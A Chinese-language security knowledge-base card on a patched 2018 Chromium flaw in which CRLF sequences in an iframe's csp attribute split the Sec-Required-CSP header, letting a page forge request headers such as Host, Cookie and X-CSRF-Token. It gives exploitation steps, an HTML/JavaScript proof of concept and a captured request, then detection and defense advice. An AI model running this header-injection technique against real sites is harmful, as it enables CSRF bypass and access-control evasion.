---
id: web-generic-crlf-chromium-iframe-csp-attribute-sec-required-csp-header-injection
title: Chromium iframe csp 属性 CRLF 注入：Sec-Required-CSP 请求头值带入 \r\n，跨域 iframe 请求可伪造 X-CSRF-Token / Host / Cookie / User-Agent 等任意请求头
type: scenario
domain: web
path: web/generic/crlf
technique: chromium-iframe-csp-attribute-crlf-sec-required-csp-header-injection
tags:
- web
- crlf
- browser
- chromium
- csp
- request-header-injection
- csrf-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1454
  verified_at: '2026-12-21T04:25:25+08:00'
  notes: 已对照原文及 DevTools 截图核对：iframe csp 属性值经 Sec-Required-CSP 请求头 CRLF 拆分注入任意请求头，PoC/抓包与原文一致（原文 PoC 中 markdown 残留的 ** 已从 csp 值去除）；原文仅给时间线（2018-06-06 稳定版修复），未给明确版本区间，未设 affected_versions。
url: /docs/web/generic/crlf/web-generic-crlf-chromium-iframe-csp-attribute-sec-required-csp-header-injection/
draft: false
kb_aliases:
- iframe csp 属性注入
- Sec-Required-CSP 注入
- 浏览器请求头注入
- Chrome CRLF 头注入
- csp 属性 CRLF
- 跨域请求任意头
---

## 一句话结论

Chromium（原文示例为 Chrome 66）支持 `<iframe>` 的 `csp` 属性（CSP Embedded Enforcement），设置 `src` 时浏览器会把该属性值原样写进 `Sec-Required-CSP` 请求头；在属性值中夹 `\r\n` 可把这个头拆成多行——任意页面的 JS 只要设置 `ifr.csp = 'script-src\r\nX-CSRF-Token: ...\r\nCookie: ...\r\nHost: ...'`，对目标域的跨域 iframe 请求就会带上攻击者伪造的任意请求头（`Host`、`Cookie`、`Referer`、`X-CSRF-Token`、`User-Agent` 等），绕过依赖这些头的安全措施。

## 原理

- `csp` 是 `<iframe>` 的 CSP Embedded Enforcement 属性：嵌入方通过它要求被嵌入文档满足指定 CSP，不满足则拒绝渲染。
- Chromium 在发起该 iframe 的导航请求时，会把 `csp` 属性值放进 `Sec-Required-CSP` 请求头（原文抓包：`Sec-Required-CSP: script-src google.com`）。
- 设置 `iframe.csp` 时只做 CSP 语法校验、不过滤换行：DevTools 中 `ifr.csp = 'abc'` 报 `'csp' attribute is not a valid policy: abc`，而 `ifr.csp = "script-src google.com"` 被接受；把 `\r\n` 嵌进合法 CSP 字符串后，拼进请求头时被拆成多行。
- 攻击者页面 `document.createElement('iframe')` + `ifr.src=目标` + 构造 `ifr.csp` + `appendChild`，受害者浏览器发往目标域的跨域请求就会带注入头。原文示例最终请求：`Host: absolutely-random-host.google`、`Sec-Required-CSP: script-src`、`X-CSRF-Token: 1234`、`User-Agent: Firefox`、`Cookie: abc` …（`Host` 也被注入值替换）。
- 危害：`Host`、`Cookie`、`Referer`、`X-CSRF-Token` 等常被应用当作可信输入用于访问控制、CSRF 防护、缓存分域，伪造它们可绕过相应校验。
- 修复：原文时间线为 5 月 23 日报告、5 月 25 日修复、6 月 6 日稳定版 Chrome 修复、6 月 20 日披露（2018 年）。

## 触发条件

- 受影响 Chromium 版本（原文请求头 UA 为 Chrome/66.0.3359.181；原文时间线：2018-06-06 稳定版 Chrome 修复）。
- 攻击者能诱导受害者在浏览器里执行攻击者页面脚本（请求由受害者浏览器环境、网络出口发出）。
- 目标应用依赖可被注入的请求头（Host / Referer / X-CSRF-Token / Cookie / User-Agent 等）做安全校验。

## 利用步骤

1. 动态创建 iframe：`const ifr = document.createElement('iframe'); ifr.src = 'http://target.example/';`
2. 设置 `ifr.csp`：以一个合法 CSP 片段开头（如 `script-src`），后接 `\r\n` 与要注入的请求头（`X-CSRF-Token:`、`User-Agent:`、`Cookie:`、`Host:` 等），末尾再接回合法片段以通过属性校验。
3. `document.body.appendChild(ifr)`：浏览器随即发出带注入头的导航请求（原文示例见 PoC 下方）。
4. 目标站按被注入头的行为（伪造的 Host/Cookie/X-CSRF-Token/Referer 等）完成绕过。

## PoC

```html
<!doctype html><meta charset=utf-8>
<script>
 const ifr = document.createElement('iframe');
 ifr.src = 'http://target.example/';
 ifr.csp = 'script-src\r\nX-CSRF-Token: 1234\r\nUser-Agent: Firefox\r\nCookie: abc\r\nHost: absolutely-random-host.google';
 document.body.appendChild(ifr);
</script>
```

```http
GET / HTTP/1.1
Host: absolutely-random-host.google
Connection: keep-alive
Upgrade-Insecure-Requests: 1
Sec-Required-CSP: script-src
X-CSRF-Token: 1234
User-Agent: Firefox
Cookie: abc
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,image/apng,*/*;q=0.8
Accept-Encoding: gzip, deflate
Accept-Language: pl-PL,pl;q=0.9,en-US;q=0.8,en;q=0.7
```

## 变体与关联

- 变体：原文提到同期某 PDF 阅读器插件的客户端请求也存在类似的任意请求头注入（仅一句带过，无细节）。
- 关联：其它「换行注入 → 请求头注入」的既有卡：[[web-generic-crlf-python-urllib-status-line-request-splitting-ssrf]]、[[web-generic-crlf-php-fsockopen-host-header-injection]]、[[web-generic-crlf-nodejs-unicode-latin1-truncation-request-splitting]]、[[web-generic-crlf-cfitsio-efs-http-request-header-injection]]（均为服务端/客户端库把可控输入拼进请求；本条是浏览器自身 `iframe.csp` 属性生成的 `Sec-Required-CSP` 头被 CRLF 拆分）。

## 检测与防御

- 防御：升级到已修复版本的 Chromium/Chrome；服务端不要单独依赖 `Host`/`Referer`/`X-CSRF-Token`/`Cookie` 等客户端可影响头做唯一信任依据，CSRF 校验叠加 Origin/会话绑定与服务端状态。
- 检测：请求中 `Sec-Required-CSP` 头值含换行、非 CSP 文本或异常片段；单请求出现互相矛盾/重复的 Host、Cookie、User-Agent 头；WAF 对头值里的 CR/LF 与重复头告警。
